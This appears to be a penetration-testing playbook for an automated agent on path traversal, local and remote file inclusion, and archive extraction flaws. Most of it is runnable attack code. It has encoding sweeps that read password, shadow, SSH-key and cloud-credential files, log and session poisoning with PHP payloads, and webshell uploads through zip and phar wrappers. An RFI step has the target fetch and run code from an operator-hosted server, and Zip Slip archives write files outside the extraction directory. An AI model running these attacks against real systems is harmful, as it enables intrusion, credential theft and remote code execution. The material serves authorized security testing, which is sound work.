---
name: path-traversal-lfi-rfi
category: vulnerabilities
aliases: ["path-traversal-lfi-rfi"]
description: "Path traversal, LFI and RFI: anchor traversal on a file the application itself uses, walk encodings and normalisation mismatches to arbitrary file read, then escalate through wrappers, log poisoning, phar deserialisation and archive extraction to code execution."
depends_on: []
---

# Path Traversal / LFI / RFI

Improper file path handling and dynamic inclusion turn a file reference into sensitive file
disclosure, source leakage, SSRF pivots and code execution. The broken assumption is always
the same: the application checks the string it receives, while the filesystem resolves the
string after decoders, proxies, aliases and interpreters have each had a turn. Treat every
user-influenced path, name and scheme as untrusted, and prove the read against a control the
application itself serves before claiming traversal.

Anchoring matters more than payload count. Anchor the traversal on a filename you have
observed the application use, on the webroot an error message disclosed, or on the stack's
document root; guessing filenames wastes requests and produces false negatives.

## Mechanism

| # | Mechanism | Concrete surface | Broken assumption | First test |
|---|---|---|---|---|
| T1 | Naive path join | download, preview, export, report, attachment, invoice, font, css and avatar handlers taking `file`, `path`, `include`, `page`, `view`, `dir`, `template`, `lang`, `theme`, `log`, `download`, `export` | concatenating a base directory with user input is safe | P1, P2 |
| T2 | Validation before decoding | filter inspects raw input, then a decoder or framework normalises it once more | checking the string the app receives checks the path the filesystem opens | P3 |
| T3 | Proxy and backend normalisation mismatch | nginx alias/root, try_files, CDN, WAF, double decoding, `%2f` vs `/`, `..;/` | every layer decodes and normalises the same way | P5 |
| T4 | Absolute path and mode flip | leading `/`, `C:`, UNC, NT path prefixes, Windows device names, alternate data streams | a relative-path guard also blocks absolute paths and mode switches | P4 |
| T5 | Application-specific separator | Atlassian `::`, matrix `;`, `|`, NUL, backslash; sanitiser that strips only `/` and `.` | removing slashes and dot segments removes traversal | P6 |
| T6 | Include sink | include/require, template load and view resolution (PHP Smarty/Twig/Blade, Java JSP/FreeMarker/Velocity, Node ejs/handlebars/pug), email templates, CMS themes and plugins, language file loader | reading a file and executing it are different risk levels | P7 |
| T7 | Wrapper and stream abuse | `php://filter`, `zip://`, `phar://`, `data://`, `expect://`, log and session files | only real filesystem paths reach the include | P7 to P11 |
| T8 | Archive entry names | unzip/untar endpoint, import job, backup restore, package manager, archive preview, image/PDF/Office conversion and thumbnail pipelines | extraction stays inside the destination directory | P13 |
| T9 | Remote inclusion | `allow_url_include` and `allow_url_fopen`, fetchers that eval retrieved content, SSRF-to-exec bridges | only local files are ever included | P12 |
| T10 | Metadata-derived path | EXIF, IPTC, PDF properties, Office document properties used for storage naming | metadata is not user input | P15 |
| T11 | Client-side path traversal | URL parameter becomes a same-origin API path segment in client code (`?next=../admin/settings`) | the server-side path guard covers a path the browser builds | P16 |
| T12 | Directory listing as amplifier | Java lists a directory when given one; an error message discloses the webroot | a failed filename guess ends the test | P14 |

## Discovery Signals

| Signal | Where to Find | Why Vulnerable |
|---|---|---|
| File download endpoint with `file=` or `path=` param | URL analysis | direct file reference without validation |
| Image or thumbnail resizer with a path or URL input | feature scan | `?image=/path/to/file` often traversal-vulnerable |
| Template or theme selector with user input | feature scan | `?template=user_theme` becomes `?template=../../etc/passwd` |
| PDF or report generator with dynamic content | feature scan | server reads files for report inclusion |
| Log viewer or file browser UI | admin panel | direct filesystem access with traversal potential |
| Import/export with a file path | feature scan | file path in upload or download handler |
| Language or locale file loader | feature scan | `?lang=en` becomes `?lang=../../etc/passwd%00` |
| Archive upload (ZIP/TAR) processing | feature scan | Zip Slip: files with `../` in paths escape the extraction dir |
| nginx with an `alias` directive | server config fingerprint | missing trailing slash in alias means path escape |
| Static file server (Express static, Apache) | framework fingerprint | middleware path normalisation differences |
| Avatar or profile picture upload | feature scan | filename stored without sanitisation |
| Static asset paths (`/assets/`, `/static/`, `/_next/static/`) | bundle and HTML analysis | classic file handlers that newer audits skip |
| Backup or restore feature | admin panel | restore from a user-specified path |

## File Targets by Stack

| Stack | High-Value Files | What They Contain |
|---|---|---|
| Linux (any) | `/etc/passwd`, `/etc/shadow`, `/etc/hosts`, `/proc/self/environ`, `/proc/self/cmdline`, `/proc/1/cgroup` | user list, password hashes, environment variables, container detection |
| Windows (any) | `C:\Windows\win.ini`, `C:\Windows\System32\drivers\etc\hosts`, `C:\inetpub\wwwroot\web.config` | system config, IIS config |
| Node.js | `package.json`, `.env`, `node_modules/.package-lock.json` | dependencies, secrets, exact versions |
| Python/Django | `settings.py`, `.env`, `requirements.txt`, `manage.py` | SECRET_KEY, DB credentials, app structure |
| Python/Flask | `app.py`, `config.py`, `.env`, `instance/config.py` | app config, secret key |
| PHP | `wp-config.php`, `.env`, `config.php`, `/etc/php.ini` | DB creds, salts, PHP config |
| Java/Spring | `application.properties`, `application.yml`, `WEB-INF/web.xml` | DB connection, cloud keys |
| Ruby/Rails | `config/database.yml`, `config/secrets.yml`, `config/master.key` | DB creds, encryption key |
| Docker | `/.dockerenv`, `/proc/1/cgroup`, `docker-compose.yml` | container detection, service map |
| Cloud | `/proc/self/environ` for `AWS_*`, `~/.aws/credentials`, `~/.config/gcloud/credentials.db` | cloud provider credentials |
| SSH | `~/.ssh/id_rsa`, `~/.ssh/authorized_keys`, `~/.ssh/known_hosts` | private keys, server list |
| Git | `.git/config`, `.git/HEAD`, `.git/index` | repository info, source reconstruction |

## Tests

Work the same five steps every time: inventory the file operations (downloads, previews,
templates, logs, exports, imports, report engines, uploads, extractors); identify where user
input joins a path or an include; probe normalisation and encodings; compare the proxy and the
application response; then escalate from disclosure to influence to execution. Run the tests in
order and stop when a test proves the next step is impossible, recording the negative. Variables:

```bash
export TARGET='https://app.example.com'
export PARAM='file'
export SESSION='session=<value>'
export MARK="traversal-$(date +%s)"
# in-root control: a file this endpoint or its static layer legitimately serves
export CONTROL='/static/css/app.css'
```

### P1 - In-root control

A traversal claim needs a baseline from the same endpoint. Fetch a file the application
itself serves, hash it, then use that hash to prove out-of-root content is different.

```bash
curl -sS -G "$TARGET/download" --data-urlencode "$PARAM=$CONTROL" \
  -o /tmp/p1.control -w 'control_status=%{http_code} bytes=%{size_download}\n'
sha256sum /tmp/p1.control
head -c 80 /tmp/p1.control; echo
```

### P2 - Direct canonical traversal

```bash
# query-parameter sink: small canonical files first
curl -sS -G "$TARGET/download" --data-urlencode "$PARAM=../../etc/hosts" \
  -o /tmp/p2.hosts -w 'status=%{http_code} bytes=%{size_download}\n'
grep -c 'localhost' /tmp/p2.hosts
curl -sS -G "$TARGET/download" --data-urlencode "$PARAM=../../../../etc/passwd" \
  -o /tmp/p2.passwd -w 'status=%{http_code} bytes=%{size_download}\n'
grep -c 'root:x:0:0' /tmp/p2.passwd
# path-segment sink: --path-as-is stops curl from squashing the traversal itself
curl -sS --path-as-is "$TARGET/static/../../../../etc/passwd" \
  -o /tmp/p2.path -w 'status=%{http_code} bytes=%{size_download}\n'
grep -c 'root:x:0:0' /tmp/p2.path
# Windows target
curl -sS -G "$TARGET/download" --data-urlencode "$PARAM=..\\..\\..\\..\\windows\\win.ini" \
  -o /tmp/p2.win -w 'status=%{http_code} bytes=%{size_download}\n'
grep -ci '\[extensions\]' /tmp/p2.win
```

A read that matches the in-root control exactly and does not match a known file body is not
traversal; see False Positives.

### P3 - Encoding and depth sweep

Send every variant through a raw request line so no client normalises it first. Depth starts
at one and grows until the path resolves; the marker list tells you which file answered.

```bash
python3 - <<'PY'
import os, http.client, urllib.parse
host = urllib.parse.urlsplit(os.environ['TARGET'])
port = host.port or (443 if host.scheme == 'https' else 80)
Variants = [
  "../../../../etc/passwd",
  "..%2f..%2f..%2f..%2fetc%2fpasswd",
  "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
  "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd",
  "%c0%ae%c0%ae%c0%af%c0%ae%c0%ae%c0%afetc%c0%afpasswd",
  "%c0%2e%c0%2e%c0%af%c0%2e%c0%2e%c0%afetc%c0%afpasswd",
  "..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd",
  "..\\..\\..\\..\\windows\\win.ini",
  "..%5c..%5c..%5cwindows%5cwin.ini",
  "....//....//....//etc/passwd",
  "..../..../..../etc/passwd",
  "....\\/....\\/....\\/etc/passwd",
  "./././etc/passwd",
  "..%09/..%09/..%09/etc/passwd",
  "..%0a/..%0a/..%0a/etc/passwd",
  "../../../../windows/win.ini.",
  "../../../../WINDOWS/System32/drivers/etc/hosts.",
  "../../../../etc/passwd%00.png",
  "../../../../etc/passwd/.",
  "/etc/passwd",
  "..\\/..\\/..\\/etc/passwd",
  "../../etc",
]
markers = {"passwd": b"root:x:0:0", "winini": b"[extensions]", "shadow": b"root:$",
           "listing": b"Index of", "webxml": b"<web-app"}
for v in Variants:
    path = "/download?file=" + v
    if host.scheme == 'https':
        conn = http.client.HTTPSConnection(host.hostname, port, timeout=15)
    else:
        conn = http.client.HTTPConnection(host.hostname, port, timeout=15)
    try:
        conn.request("GET", path, headers={"Host": host.hostname,
                                           "Cookie": os.environ.get('SESSION','')})
        r = conn.getresponse(); body = r.read()
        hits = [k for k, m in markers.items() if m in body]
        print(f"{r.status:<4} {len(body):<7} {hits} {v}")
    except Exception as e:
        print("ERR ", v, e)
    finally:
        conn.close()
PY
```

Interpretation order: first variant that returns out-of-root content names the decoder that
survives. If none do but status or length changes, keep going to P4, P5 and P6, then read the
response as an oracle through `blind-oracle-harness`. Two legacy stacks still matter: trailing
dots and spaces fold away on Windows, and a path longer than the platform limit may truncate
before the guard runs, so add a long padded segment when the target is old Windows or an old
PHP build.

### P4 - Absolute path, mode flip and Windows specials

```bash
# absolute paths without traversal, in case the app prefixes but accepts absolute
curl -sS -G "$TARGET/download" --data-urlencode "$PARAM=/etc/passwd"; echo
# a colon or a leading drive letter can switch resolution mode (webroot-relative to absolute)
curl -sS -G "$TARGET/download" --data-urlencode "$PARAM=c:\\windows\\win.ini"; echo
curl -sS -G "$TARGET/download" --data-urlencode "$PARAM=C:/Windows/System32/drivers/etc/hosts"; echo
# Windows device names, UNC and alternate data streams
curl -sS -G "$TARGET/download" --data-urlencode "$PARAM=..\\..\\..\\..\\Windows\\System32\\drivers\\etc\\hosts"; echo
curl -sS -G "$TARGET/download" --data-urlencode "$PARAM=\\\\127.0.0.1\\c$\\windows\\win.ini"; echo
curl -sS -G "$TARGET/download" --data-urlencode "$PARAM=../../../../etc/passwd::$DATA"; echo
```

The corpus case where a colon flipped a .NET handler from webroot-relative to absolute is
`synack-026`: the source read `!path1.Contains(":") ? Server.MapPath(path1) : path1`. Test a
colon even when `../` is blocked.

### P5 - Proxy and server normalisation mismatch

```bash
# nginx alias without a trailing slash: /static../ resolves outside /var/www/static
curl -sS --path-as-is "$TARGET/static../etc/passwd"; echo
# root plus location merge
curl -sS --path-as-is "$TARGET/files/../../../etc/passwd"; echo
# encoded slash: proxy does not decode, backend does
curl -sS --path-as-is "$TARGET/static%2f../../../../etc/passwd"; echo
# Tomcat semicolon path parameter: the path guard sees a static path, the servlet strips ;..
curl -sS --path-as-is "$TARGET/..;/..;/..;/..;/etc/passwd"; echo
# double encoding for a proxy that decodes once
curl -sS --path-as-is "$TARGET/..%252f..%252f..%252fetc%252fpasswd"; echo
```

Vulnerable nginx shapes worth recognising from the response or from config:

```nginx
# VULNERABLE: alias without a trailing slash
location /static {
    alias /var/www/static;
}
# /static../etc/passwd resolves to /var/www/etc/passwd

# VULNERABLE: root plus a location that accepts traversal
location /files {
    root /var/www;
}

# VULNERABLE: try_files hands the raw URI to the interpreter
location / {
    try_files $uri $uri/ /index.php?file=$uri;
}
```

Also test `..;/` against any Tomcat or Java backend: it is the common bypass for a path guard
that runs before the servlet maps the path. Compare a request sent through the proxy or CDN with
the same request sent directly to the backend where that is possible: the layer that decodes
differently is the finding, so keep both responses as evidence.

### P6 - Application-specific separators

```bash
# Atlassian style: sanitiser strips / . ; but not ::
curl -sS --path-as-is "$TARGET/download/resources/jira.webresources:color-picker-popup/images/..::..::..::..::..::WEB-INF::web.xml" | head -c 400; echo
# matrix parameter separator: /..;/ on other engines, ; after a segment
curl -sS --path-as-is "$TARGET/static/..;/etc/passwd"; echo
# pipe and NUL were used by other parser families; send them literally
python3 - <<'PY'
import os, http.client, urllib.parse
host = urllib.parse.urlsplit(os.environ['TARGET'])
port = host.port or (443 if host.scheme == 'https' else 80)
for v in ["..|..|..|etc|passwd", "../../../etc/passwd%00.png", "..%00/..%00/etc/passwd"]:
    c = http.client.HTTPSConnection(host.hostname, port, timeout=15) if host.scheme == 'https' \
        else http.client.HTTPConnection(host.hostname, port, timeout=15)
    try:
        c.request("GET", "/download?file=" + v, headers={"Host": host.hostname})
        r = c.getresponse(); b = r.read()
        print(r.status, len(b), v)
    finally:
        c.close()
PY
```

When generic traversal is blocked, enumerate the product's own separator list and compare it
with the sanitiser's strip list; a patch diff names the delimiter the fix added.

### P7 - LFI wrappers: prove inclusion and read source

```bash
# read application source, base64 encoded so it survives binary output
curl -sS -G "$TARGET/page" --data-urlencode "$PARAM=php://filter/convert.base64-encode/resource=index.php" \
  -o /tmp/p7.b64 -w 'status=%{http_code} bytes=%{size_download}\n'
python3 - <<'PY'
import base64
raw = open('/tmp/p7.b64','rb').read().strip()
try:
    print(base64.b64decode(raw)[:300].decode('utf-8','replace'))
except Exception as e:
    print('not base64:', e, raw[:80])
PY
# include a benign local file through a wrapper that needs no PHP source
curl -sS -G "$TARGET/page" --data-urlencode "$PARAM=php://filter/resource=/etc/passwd" | head -c 200; echo
# zip wrapper over a file you uploaded (built in P10), and data:// for inline content
curl -sS -G "$TARGET/page" --data-urlencode "$PARAM=zip:///tmp/upload.zip#shell.php" | head -c 200; echo
curl -sS -G "$TARGET/page" --data-urlencode "$PARAM=data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==" | head -c 200; echo
```

Reading source with `php://filter/convert.base64-encode` is non-destructive and is the right
first proof of inclusion. Log and session poisoning lives in P8 and P9; upload and zip in
P10, phar in P11, expect in P12.

### P8 - Log poisoning to code execution

Inject a payload into a file the application writes, then include that file. Every access
log, error log and proxy log the web user can read is a candidate.

```bash
# one-line PHP behind a marker; keep it minimal and non-destructive
export PHPPAY='<?php echo "PWN-".php_uname(); ?>'
for LOG in /proc/self/environ /var/log/apache2/access.log /var/log/nginx/access.log /var/log/httpd/access_log /var/log/mail.log /var/log/auth.log /var/log/php-fpm/error.log; do
  # inject the payload into the log through the User-Agent
  curl -sS -A "$PHPPAY" "$TARGET/" -o /dev/null
  # include it and look for the marker
  OUT=$(curl -sS -G "$TARGET/page" --data-urlencode "$PARAM=$LOG")
  echo "$LOG -> $(printf '%s' "$OUT" | grep -c 'PWN-')"
done
```

On Linux, try `/proc/self/environ` first: it is world-readable, holds every environment
variable including database credentials and API keys, and a header that reaches the environment
writes into it. Framework cache directories are the same idea with a different path. Once a
container is detected through `/proc/1/cgroup`, note that the read may be sandboxed to the
container, but shared volumes and mounted config turn the same primitive into host exposure.

Mail log and SSH log are the same technique with a different write primitive: an email with
the payload in the subject or body writes `/var/log/mail.log`, and an SSH login attempt with
the payload as the username writes `/var/log/auth.log`. Both are covered by the loop above;
trigger them with the mail and SSH clients on the operator host when the target exposes them.

### P9 - Session file poisoning

Needs a write into your own session data. Set the payload as a profile field, then include
your session file.

```bash
# 1. write controlled data into the session (authenticated); jq builds valid JSON around the payload
jq -n --arg p "$PHPPAY" '{displayName: $p}' > /tmp/p9.json
curl -sS -X POST "$TARGET/api/profile" -H 'Content-Type: application/json' \
  -H "Cookie: $SESSION" --data @/tmp/p9.json -o /dev/null -w 'write=%{http_code}\n'
# 2. find and include the session file: the cookie value is the session id
SID=$(printf '%s' "$SESSION" | sed -n 's/.*=[ ]*//p')
for P in "/tmp/sess_$SID" "/var/lib/php/sessions/sess_$SID" "/var/lib/php5/sess_$SID"; do
  echo "$P -> $(curl -sS -G "$TARGET/page" --data-urlencode "$PARAM=$P" | grep -c 'PWN-')"
done
```

### P10 - Upload plus traverse, and the zip wrapper

Any upload whose stored filename is user-influenced is a path-traversal write primitive and
an LFI include target.

```bash
# build a PHP payload inside a polyglot name that passes a naive image check
printf 'GIF89a<?php echo "PWN-".php_uname(); ?>'  > "/tmp/$MARK.php.gif"
curl -sS -X POST "$TARGET/api/upload" -H "Cookie: $SESSION" \
  -F "file=@/tmp/$MARK.php.gif;filename=$MARK.php.gif" -o /tmp/p10.up -w 'upload=%{http_code}\n'
# read the stored path from the response (adjust the key to the app), then include it
curl -sS -G "$TARGET/page" --data-urlencode "$PARAM=../../uploads/$MARK.php.gif" | head -c 200; echo
# zip wrapper: upload a zip that contains the payload, include through zip://
python3 - <<'PY'
import os, zipfile
mark = os.environ['MARK']
with zipfile.ZipFile('/tmp/upload.zip','w') as z:
    z.writestr('shell.php', '<?php echo "PWN-".php_uname(); ?>')
print('/tmp/upload.zip', mark)
PY
curl -sS -X POST "$TARGET/api/upload" -H "Cookie: $SESSION" -F "file=@/tmp/upload.zip" -o /dev/null -w 'zipup=%{http_code}\n'
curl -sS -G "$TARGET/page" --data-urlencode "$PARAM=zip:///tmp/upload.zip#shell.php" | head -c 200; echo
```

Upload temp names are a separate race: include the temporary upload path before the file is
moved, using the include wrapper the application exposes.

### P11 - Phar deserialisation

A `phar://` include deserialises the archive manifest before any PHP file runs. PHP is not
installed in this image, so the archive is built on the operator host; the in-image fallback
is to test the same include with `zip://` (P10) and report the phar sink as a candidate.

```bash
# Operator host only (php-cli not available in the image):
php -d phar.readonly=0 -r '$p=new Phar("/tmp/payload.phar"); $p->startBuffering(); $p->addFromString("a.txt","x"); $p->setStub("<?php __HALT_COMPILER(); ?>"); $p->stopBuffering();'
# then upload the phar with an image extension and include it; the gadget chain is app-specific
curl -sS -X POST "$TARGET/api/upload" -H "Cookie: $SESSION" \
  -F "file=@/tmp/payload.phar;filename=$MARK.jpg" -o /dev/null -w 'pharup=%{http_code}\n'
curl -sS -G "$TARGET/page" --data-urlencode "$PARAM=phar:///tmp/uploads/$MARK.jpg/a.txt" | head -c 200; echo
```

If a populated autoloader and a usable gadget chain exist, this is a deserialisation RCE;
otherwise a phar read with no deserialisation is a file-read duplicate of P7.

### P12 - RFI and expect://

RFI needs `allow_url_include` or an application fetcher that evals retrieved content. Prove
the fetch with a collaborator before claiming execution.

```bash
# 1. prove the target fetches a remote include at all: use the collaborator URL as the include
export OOB='https://<token>.<oob-host>/oob/<token>'
curl -sS -G "$TARGET/page" --data-urlencode "$PARAM=$OOB/include.php" -o /dev/null -w 'fetch=%{http_code}\n'
# then oob_hits shows the hit with remote_addr and request line
# 2. prove execution: host the payload on the operator host and include it there
cat > /tmp/rfi.txt <<'PAY'
<?php echo "RFI-".php_uname(); ?>
PAY
python3 -m http.server 8000 --directory /tmp          # operator-controlled host, not the target
curl -sS -G "$TARGET/page" --data-urlencode "$PARAM=http://OPERATOR-HOST:8000/rfi.txt" | head -c 200; echo
# if HTTP egress is blocked, try data:// (no remote fetch) and expect:// (direct command)
curl -sS -G "$TARGET/page" --data-urlencode "$PARAM=data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==" | head -c 200; echo
curl -sS -G "$TARGET/page" --data-urlencode "$PARAM=expect://id" | head -c 200; echo
# protocol handlers to try after http: https, ftp, and language-specific streams
```

A `data://` include that executes proves the include-to-execution half without remote
inclusion; the remote half still needs the collaborator hit or the fetched payload output.
When remote includes are disabled, chain the same sink with upload or log poisoning (P8 to
P11) instead of trying to make RFI work.

### P13 - Archive extraction (Zip Slip)

Create the archive, upload it, trigger extraction, then read back the file that was written
outside the destination. Entry names may be relative traversal or absolute paths; both escape
the destination when the extractor does not canonicalise before write. The marker is the
proof, even when the response says success.

```bash
python3 - <<'PY'
import os, zipfile, tarfile, io
mark = os.environ['MARK']
target = "../../../../tmp/" + mark + ".txt"
with zipfile.ZipFile('/tmp/slip.zip','w') as z:
    z.writestr(target, "zip-slip-" + mark)
print("zip entry:", target)
# tar with a regular traversal name
with tarfile.open('/tmp/slip.tar','w') as t:
    data = ("zip-slip-" + mark).encode()
    ti = tarfile.TarInfo(target); ti.size = len(data)
    t.addfile(ti, io.BytesIO(data))
# tar with a symlink entry pointing outside the extraction directory
with tarfile.open('/tmp/slip-symlink.tar','w') as t:
    ti = tarfile.TarInfo("link"); ti.type = tarfile.SYMTYPE; ti.linkname = "/etc/passwd"
    t.addfile(ti)
print("tar entries ready")
PY
for A in slip.zip slip.tar slip-symlink.tar; do
  curl -sS -X POST "$TARGET/api/import" -H "Cookie: $SESSION" -F "file=@/tmp/$A" -o /dev/null -w "$A upload=%{http_code}\n"
done
# mark it read: read the written marker back through the traversal you already proved
curl -sS -G "$TARGET/download" --data-urlencode "$PARAM=../../../../tmp/$MARK.txt"; echo
```

Zip Slip is format-independent. The same `../` entry rule applies across archive types:

| Archive Type | Vulnerability | Test |
|---|---|---|
| ZIP | entry name `../../../tmp/evil.php`, or an absolute path entry | python3 `zipfile`, P13 |
| TAR | traversal name, or a symlink entry pointing outside the extract dir | python3 `tarfile`, P13 |
| TAR.GZ | the same TAR payload, gzipped | `gzip /tmp/slip.tar` then upload |
| 7z | the same traversal patterns; less commonly tested, so more often missed | operator host with 7z; fallback is ZIP and TAR coverage |
| Java JAR | a JAR is a ZIP | rename `/tmp/slip.zip` to `.jar` and upload |
| XLSX, DOCX | Office files are ZIP containers | patch entries with python3 `zipfile` (P15 pattern) |
| `.gem`, `.whl`, `.nupkg`, `.crate` | package formats are ZIP-based | build with `zipfile` and use the package upload route |
| `.deb`, `.nupkg` | `.deb` is an ar archive containing tar members | the tar entry rule applies to the inner member |

A symlink entry is the case extractors miss: they check entry names for `../` and follow a
link outside the destination on write or on later read. Verify symlink handling and path
canonicalisation before extraction, not after.

### P14 - Directory listing and wordlist through the traversal

On Java and some other stacks, requesting a directory returns a listing. Use it to enumerate
before guessing filenames, then run a wordlist through the traversal rather than against the
URL.

```bash
# omit the filename and ask for the directory
curl -sS --path-as-is "$TARGET/web/product_logo?logo=../../etc" -o /tmp/p14.listing -w 'status=%{http_code}\n'
grep -o 'href="[^"]*"' /tmp/p14.listing | head -20
# ffuf is baked into the image: enumerate through the traversal with the bundled list
ffuf -u "$TARGET/web/product_logo?logo=../../etc/FUZZ" -w /opt/wordlists/common-paths.txt \
  -H "Cookie: $SESSION" -mc 200,301,403 -o /tmp/p14.ffuf.json -of json
```

When an error message discloses the absolute webroot (P5 error bodies), re-run the wordlist
through the traversal at the disclosed depth instead of against the URL.

### P15 - Metadata-derived filenames

If the application stores a file under a name it read from metadata, the metadata field is a
path traversal write primitive.

```bash
# Operator host: exiftool is not installed in the image; supply any real JPEG as /tmp/photo.jpg.
exiftool -IPTC:Caption-Abstract="../../../../var/www/html/$MARK.php" -o /tmp/meta.jpg /tmp/photo.jpg
# In-image fallback: a DOCX is a ZIP; patch document properties with python3 stdlib.
# Use any real DOCX as /tmp/template.docx; the title element must exist for the replace.
python3 - <<'PY'
import os, zipfile
mark = os.environ['MARK']
src, dst = '/tmp/template.docx', '/tmp/meta.docx'
with zipfile.ZipFile(src) as zin, zipfile.ZipFile(dst, 'w', zipfile.ZIP_DEFLATED) as zout:
    for item in zin.infolist():
        data = zin.read(item.filename)
        if item.filename == 'docProps/core.xml':
            data = data.replace(b'<dc:title>Template</dc:title>',
                                ('<dc:title>../../../../var/www/html/%s.php</dc:title>' % mark).encode())
        zout.writestr(item, data)
print(dst)
PY
curl -sS -X POST "$TARGET/api/documents" -H "Cookie: $SESSION" -F "file=@/tmp/meta.docx" -o /tmp/p15.up -w 'upload=%{http_code}\n'
cat /tmp/p15.up | head -c 400; echo
```

Metadata is attacker-controlled text that survives upload validation focused on pixels or
content, so check the stored name and path after upload, then ask whether that path is
served or included.

### P16 - Client-side path traversal

When a URL parameter becomes a path segment in a same-origin API call built by client code,
the browser normalises it and the server sees a different path than its guard checked.

```bash
# replay the request the client builds after resolving the parameter
curl -sS --path-as-is "$TARGET/api/files/../admin/settings" -H "Cookie: $SESSION" -o /tmp/p16.a -w 'a=%{http_code}\n'
curl -sS --path-as-is "$TARGET/api/files/%2e%2e/admin/settings" -H "Cookie: $SESSION" -o /tmp/p16.b -w 'b=%{http_code}\n'
# the browser path is authoritative: verify in the browser with the real route, then compare the API result
```

The HTTP part proves the server accepts the normalised path; the client part proves a victim's
browser can be made to request it. Both belong in the finding.

### P17 - Automation and operator-installed tools

ffuf is baked into the image and covers content discovery and P14. Traversal-specific
fuzzers are operator-installed.

```bash
# baked in: brute force through a traversal and through path variants
ffuf -u "$TARGET/FUZZ" -w /opt/wordlists/common-paths.txt -mc 200,301,403 -o /tmp/p17.json -of json
# Operator host only, not in the image: dotdotpwn enumerates depth and encoding variants
git clone https://github.com/wireghoul/dotdotpwn /opt/dotdotpwn
perl /opt/dotdotpwn/dotdotpwn.pl -m http -h "$HOST" -u "/download?file=" -f /etc/passwd -d 8 -k passwd
```

In-image fallback for depth and encoding is the P3 python3 sweep; it is small enough to run
per parameter and produces the same evidence.

## Escalation Matrix

Read a file is the middle of the chain, not the end of the finding. The moment inclusion is
confirmed, run this matrix before filing: log poisoning and upload-plus-include take minutes
and change the class of the report. The table lists the LFI-to-execution paths and the test
that proves each one.

| Technique | Prerequisite | Steps | Test |
|---|---|---|---|
| Log poisoning | LFI plus a writable, readable log | inject PHP into User-Agent, request to create a log entry, include the log file | P8 |
| Session file poisoning | LFI plus PHP sessions on disk | write the payload into your own session data, include `/tmp` session file | P9 |
| PHP filter chains | LFI in PHP | `php://filter/convert.iconv.UTF-8.CSISO2022KR`-style chains convert between charsets; a generated chain writes arbitrary bytes into a file stream | P7 (read), operator chain generator for write |
| `/proc/self/environ` | LFI plus a writable environment field | inject the payload into User-Agent or a header that lands in the environment, include `/proc/self/environ` | P8 loop |
| Upload plus traverse | file upload plus LFI | upload a `.php` inside an image name, include the uploaded file | P10 |
| Zip wrapper | LFI in PHP plus upload | upload a ZIP containing PHP, include `zip://uploaded.zip#shell.php` | P10 |
| Phar deserialisation | LFI in PHP plus upload | upload a phar with an image extension, include `phar://uploaded.jpg/a.txt` | P11 |
| Expect wrapper | LFI plus `expect://` enabled | `expect://id` for direct command execution; rare, still worth one request | P12 |
| Mail log | LFI plus outbound mail | send mail with PHP in the subject or body, include `/var/log/mail.log` | P8 loop |
| SSH log | LFI plus SSH access | SSH login attempt with PHP as the username, include `/var/log/auth.log` | P8 loop |
| Include of a fetched remote file | RFI conditions | host a payload, include the HTTP URL, confirm the fetch with the collaborator | P12 |
| Template engine load | LFI plus a dynamic template or view name | point the template loader at an uploaded or poisoned file | P10, P12 |

## Decision Tree

```text
file-ish parameter found
+- P1 in-root control rejected or ignored
|  `- endpoint is not a file sink; look for previews, exporters, report engines, includes
+- P2 returns known file content
|  +- content hash differs from P1 control and matches /etc/passwd -> traversal confirmed
|  |  +- read secrets next (File Targets): app config, env, cloud creds, keys
|  |  +- if the sink is an include -> P7 to P12 for execution
|  |  `- if it is a download -> stop at file read plus secrets, report impact from data
|  +- 200 with in-root content only -> path is normalised inside the root
|  |  +- try absolute path and colon mode flip (P4)
|  |  `- try proxy/upstream variants (P5) before calling it allowlisted
|  `- 400/403/404 with the payload echoed -> a guard exists, not a proof
+- no content, error text names a real path
|  `- canonical webroot disclosed -> enumerate THROUGH the traversal (P14), then retry depth
+- no content, no error, behaviour changes (status, length, timing)
|  +- stable oracle -> blind traversal, chain blind-oracle-harness
|  `- nothing stable -> record the negative with the exact variants tried
+- include/require confirmed
|  +- wrappers work -> P7 source read -> P8 log -> P9 session -> P10 upload -> P11 phar
|  `- remote include possible -> P12 with a collaborator proof
+- archive upload present
|  `- P13 zip slip: marker written outside, read back -> file write, then webshell or config overwrite
+- filename stored from metadata
|  `- P15: traversal in metadata reaches a served or included path
+- client-side path parameter
|  `- P16: browser-built path bypasses the server guard
`- blocked everywhere on ../ and encodings
   +- product-specific separator (:: ; | NUL) -> P6
   +- Tomcat -> ..;/ ladder -> P5
   `- static asset handler -> test the asset route itself before abandoning
```

## Validation

1. Out-of-root read with an in-root control: one request reads a file outside the intended
   root, and a request with the same endpoint reads the legitimate in-root file. Prefer a small
   canonical file such as `/etc/hosts` or `/proc/self/cmdline` for the first proof to keep
   response size and noise low, and keep the hash of every body you rely on. Content and
   length differ; the out-of-root body matches a known system file.
2. Depth and attribution: state the depth and the exact encoding that resolved, and show that
   one level less does not resolve, so the read is traversal and not a coincidental file path.
3. LFI: show inclusion of a benign local file or of the application's own source through
   `php://filter/convert.base64-encode`, decoded; the decoded bytes must be valid source.
4. RFI: show the target fetched the payload: a collaborator hit, or the payload's output in
   the response. A blocked include with a validator error is not proof of safety.
5. Zip Slip: show the archive entry name, the extraction request, and the marker read back
   from outside the destination directory; the marker content is the proof.
6. LFI to execution: a unique marker echoed by the interpreter (`PWN-<mark>`) in the
   response, not a coincidence such as a sample page.
7. Reproducibility: exact requests, canonical paths, byte lengths and hashes for every body
   used as evidence; the traffic ids for each request.

Disconfirm before filing: if the same endpoint returns the same content for a benign in-root
value and for the traversal, the "file read" is the feature. If the target returns the
application's index page for every path (SPA fallback), the traversal resolution did not
happen.

## False Positives

| What it looks like | Why it mimics traversal | Discriminator |
|---|---|---|
| In-app virtual paths | `file=` values map to database or object-storage keys, not the filesystem | in-root control returns identical bytes for a virtual key; traversal variants return the same body |
| Canonicalised then allowlisted | path is normalised and constrained to a root after normalisation | traversal variant returns the root's 404 or the index page, never a system file |
| Wrappers disabled, constant templates | include syntax is refused, template path is hard-coded | a wrapper request returns a generic error while the same value as a normal file returns 404 |
| Sanitised extractor | archive extractor rejects or rewrites `../` entries and enforces the destination | upload succeeds but no marker file appears outside; check the extracted tree, not the response |
| SPA catch-all | every path returns the single-page app HTML with 200 | body is identical for every value and contains the app shell, not file content |
